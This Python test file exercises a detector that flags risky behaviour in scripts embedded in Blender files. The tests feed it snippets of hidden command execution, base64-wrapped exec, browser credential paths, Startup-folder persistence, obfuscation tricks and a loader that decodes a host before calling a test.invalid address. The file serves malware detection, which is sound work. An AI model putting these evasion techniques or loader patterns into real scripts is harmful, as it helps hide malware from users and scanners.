# SPDX-License-Identifier: GPL-3.0-or-later
import base64
import time
import unittest
from pathlib import Path

from blend_passport.analysis import analyze, driver_is_simple
from blend_passport.reader import read_blend

SAMPLES = Path(__file__).parent / "samples"


def kinds(code):
    return {b.kind for b in analyze(code).behaviors}


def sample_script(name):
    return read_blend((SAMPLES / name).read_bytes()).texts[0].body


class PlainCode(unittest.TestCase):
    def test_print_does_nothing_notable(self):
        self.assertEqual(kinds('print("hello")'), set())

    def test_real_rig_panel_does_nothing_notable(self):
        self.assertEqual(kinds(sample_script("rig_panel.blend")), set())

    def test_words_in_comments_are_ignored(self):
        self.assertEqual(kinds("# subprocess, os.system and socket\nx = 1"), set())

    def test_harmless_os_functions_are_ignored(self):
        self.assertEqual(kinds("import os\nos.path.join('a', 'b')"), set())

    def test_reading_a_file_is_not_writing(self):
        self.assertEqual(kinds("open('a.txt')"), set())


class Behaviors(unittest.TestCase):
    def test_each_kind_is_recognized(self):
        cases = {
            "network": "import urllib.request\nurllib.request.urlopen('x')",
            "programs": "import os\nos.system('x')",
            "files": "open('a.txt', 'w')",
            "dynamic": "exec('x = 1')",
            "encoded": "import base64\nbase64.b64decode('YWJj')",
            "startup": "import winreg",
            "secrets": "p = 'Chrome/User Data/Default/Login Data'",
            "persistent": "import bpy\nbpy.app.handlers.load_post.append(f)",
        }
        for kind, code in cases.items():
            with self.subTest(kind=kind):
                self.assertEqual(kinds(code), {kind})

    def test_behavior_reports_line_and_name(self):
        (found,) = analyze("import os\n\nos.system('x')").behaviors
        self.assertEqual((found.line, found.detail), (3, "os.system"))

    def test_startup_folder_path_is_persistence(self):
        self.assertIn("startup", kinds(r"p = r'Microsoft\Windows\Start Menu\Programs\Startup'"))

    def test_web_addresses_are_listed(self):
        self.assertEqual(analyze("u = 'https://test.invalid/a'").addresses,
                         ["https://test.invalid/a"])


class Hiding(unittest.TestCase):
    def test_import_alias(self):
        self.assertIn("programs", kinds("import os as o\no.system('x')"))

    def test_from_import_alias(self):
        self.assertIn("programs", kinds("from os import system as s\ns('x')"))

    def test_module_kept_in_a_variable(self):
        self.assertIn("programs", kinds("m = __import__('os')\nm.system('x')"))

    def test_split_module_name(self):
        self.assertIn("programs", kinds("__import__('o' + 's').system('x')"))

    def test_split_function_name_with_getattr(self):
        self.assertIn("programs", kinds("import os\ngetattr(os, 'sys' + 'tem')('x')"))

    def test_renamed_builtin(self):
        self.assertIn("dynamic", kinds("e = exec\ne(x)"))

    def test_builtins_attribute(self):
        self.assertIn("dynamic", kinds("import builtins\nbuiltins.exec(x)"))

    def test_chr_and_join_and_reverse(self):
        self.assertIn("programs", kinds("import os\ngetattr(os, 'metsys'[::-1])('x')"))
        self.assertIn("programs", kinds("__import__(chr(111) + ''.join(['s'])).system('x')"))

    def test_code_inside_base64_is_analyzed(self):
        hidden = base64.b64encode(b"import socket\nsocket.socket()").decode()
        result = analyze(f"import base64\nexec(base64.b64decode('{hidden}'))")
        self.assertIn("network", {b.kind for b in result.behaviors})

    def test_base64_inside_base64_is_analyzed(self):
        inner = base64.b64encode(b"import socket").decode()
        outer = base64.b64encode(
            f"import base64\nexec(base64.b64decode('{inner}'))".encode()).decode()
        self.assertIn("network", kinds(f"import base64\nexec(base64.b64decode('{outer}'))"))

    def test_fake_downloader_reveals_its_hidden_address(self):
        result = analyze(sample_script("fake_downloader.blend"))
        self.assertEqual({b.kind for b in result.behaviors}, {"network", "programs", "encoded"})
        self.assertEqual(result.addresses, ["https://test.invalid/file.zip"])


class MoreHiding(unittest.TestCase):
    """Tricks that the first version missed."""

    def test_roundabout_ways_are_recognized(self):
        hidden = base64.b64encode(b"import socket").decode()
        cases = [
            ("dynamic", "globals()['__builtins__'].exec(x)"),
            ("dynamic", "__builtins__['exec'](x)"),
            ("dynamic", "().__class__.__base__.__subclasses__()"),
            ("dynamic", "f.__globals__['x']"),
            ("dynamic", "import operator, os\noperator.attrgetter('sys' + 'tem')(os)('x')"),
            ("programs", "import bpy\nbpy.utils._os.system('x')"),
            ("programs", "import shutil\nshutil.os.system('x')"),
            ("programs", "unknown.os.system('x')"),
            ("programs", "import asyncio\nasyncio.create_subprocess_shell('x')"),
            ("files", "import io\nio.open('a', 'w')"),
            ("files", "from pathlib import Path\n(Path.home() / 'a').write_text('x')"),
            ("files", "import zipfile\nwith zipfile.ZipFile('a') as z:\n    z.extractall('b')"),
            ("network", f"import base64\np = '{hidden[:8]}'\np += '{hidden[8:]}'\nexec(base64.b64decode(p))"),
            ("network", f"exec(bytes({list(b'import socket')}))"),
        ]
        for kind, code in cases:
            with self.subTest(code=code):
                self.assertIn(kind, kinds(code))

    def test_similar_harmless_code_is_not_flagged(self):
        for code in ("import re\nre.compile('a')", "import io\nio.open('a')",
                     "node.socket.name", "collection.objects.unlink(x)", "x.__class__.__name__",
                     "import os\nos.path.exists('a')"):
            with self.subTest(code=code):
                self.assertEqual(kinds(code), set())


class ReportedCampaign(unittest.TestCase):
    """Tricks that public reports describe for the 2025 campaign.

    See tests/make_campaign_samples.py for the sources.
    """
    def test_only_the_added_lines_of_a_real_rig_script_are_flagged(self):
        body = sample_script("campaign_rig_script.blend")
        genuine = body[:body.index("import base64 as _b6")]
        self.assertGreater(genuine.count("\n"), 1000)
        self.assertEqual(analyze(genuine).behaviors, [])
        found = analyze(body).behaviors
        self.assertLessEqual({"network", "programs", "encoded"}, {b.kind for b in found})
        self.assertGreater(min(b.line for b in found), genuine.count("\n"))

    def test_masked_address_is_revealed(self):
        found = analyze(sample_script("campaign_rig_script.blend"))
        self.assertIn("https://{}.test.invalid/{}", found.addresses)

    def test_loader_address_is_listed(self):
        found = analyze(sample_script("campaign_loader.blend"))
        self.assertIn("https://loader.test.invalid/get-link", found.addresses)

    def test_mask_of_any_length_is_removed(self):
        secret = base64.b64encode(b"https://test.invalid/a").decode()
        for prefix in ("", "x", "xy", "xyz", "wxyz", "k3v9z", "p0w2r8t1q", "#!", "ab-_: "):
            for text in (prefix + secret, prefix + secret.rstrip("=")):
                with self.subTest(text):
                    found = analyze(f"x = [{text!r}]")
                    self.assertEqual(found.addresses, ["https://test.invalid/a"])
                    self.assertEqual({b.kind for b in found.behaviors}, {"encoded"})

    def test_address_hidden_in_pieces_is_declared_unknown(self):
        """The reports say the address was put together from decoded pieces."""
        host = base64.b64encode(b"loader.test.invalid").decode()
        code = ("import base64, urllib.request\n"
                f"p = ['k3v9z{host}']\n"
                "for h in p:\n"
                "    h = base64.b64decode(h[5:]).decode('utf-8')\n"
                "    urllib.request.urlopen(f'https://{h}/get-link')\n")
        self.assertLessEqual({"network", "encoded", "unknown"}, kinds(code))

    def test_ordinary_long_words_reveal_nothing(self):
        found = analyze("x = 'transform_constraint_system/upper_arm_fk_controls internationalization'")
        self.assertEqual((found.addresses, found.behaviors), ([], []))


class NotWorkedOut(unittest.TestCase):
    """When the code hides its next step, the report has to admit it."""
    def test_unknown_code_or_data_is_declared(self):
        for code in ("exec(x)", "eval(x)", "exec(compile(x, 'a', 'exec'))", "__import__(x)",
                     "import importlib\nimportlib.import_module(x)", "import base64\nbase64.b64decode(x)",
                     "import base64\nbase64.b64decode(x).decode()", "import lzma\nlzma.decompress(b'x')",
                     "import base64\nbase64.b64decode('abc')", "import os\ngetattr(os, x)('a')",
                     "exec(''.join(chr(n ^ 7) for n in [1, 2]))"):
            with self.subTest(code):
                self.assertIn("unknown", kinds(code))

    def test_own_harder_variants_are_declared(self):
        for name in ("variant_hidden_names.blend", "variant_numbers.blend"):
            with self.subTest(name):
                self.assertIn("unknown", kinds(sample_script(name)))

    def test_known_code_is_not_declared_unknown(self):
        for code in ("exec('x = 1')", "eval('1 + 1')", "exec(compile('x = 1', 'a', 'exec'))",
                     "__import__('math')", "import base64\nbase64.b64decode('YWJj').decode()",
                     "import re\nre.compile(x)", "model.eval(x)", "import os\ngetattr(os, 'sep')"):
            with self.subTest(code):
                self.assertNotIn("unknown", kinds(code))


class Unreadable(unittest.TestCase):
    def test_invalid_python_is_declared_unreadable(self):
        self.assertFalse(analyze('print "old python"').readable)

    def test_extreme_nesting_is_declared_unreadable(self):
        self.assertFalse(analyze("(" * 5000 + ")" * 5000).readable)
        self.assertFalse(analyze("x = " + "+".join(["a"] * 50000)).readable)

    def test_repeated_text_cannot_stall_the_analysis(self):
        """A file made to keep the tool busy forever would be a way around it."""
        started = time.monotonic()
        analyze("x = '" + "start menu " * 60_000 + "'")
        self.assertLess(time.monotonic() - started, 5)

    def test_startup_folder_is_found_after_a_decoy(self):
        self.assertEqual(kinds("x = '" + "start menu " * 50 + r"start menu\\programs\\startup'"), {"startup"})

    def test_null_bytes_are_declared_unreadable(self):
        self.assertFalse(analyze("a = 1\0").readable)


class Drivers(unittest.TestCase):
    def test_math_expression_is_simple(self):
        for expression in ("sin(frame / 10) * 2", "var * 0.5", "max(a, b) if a else 0"):
            self.assertTrue(driver_is_simple(expression), expression)

    def test_anything_else_is_not_simple(self):
        for expression in ("__import__('os').getpid()", "self.name", "my_function(var)", "a b"):
            self.assertFalse(driver_is_simple(expression), expression)


if __name__ == "__main__":
    unittest.main()
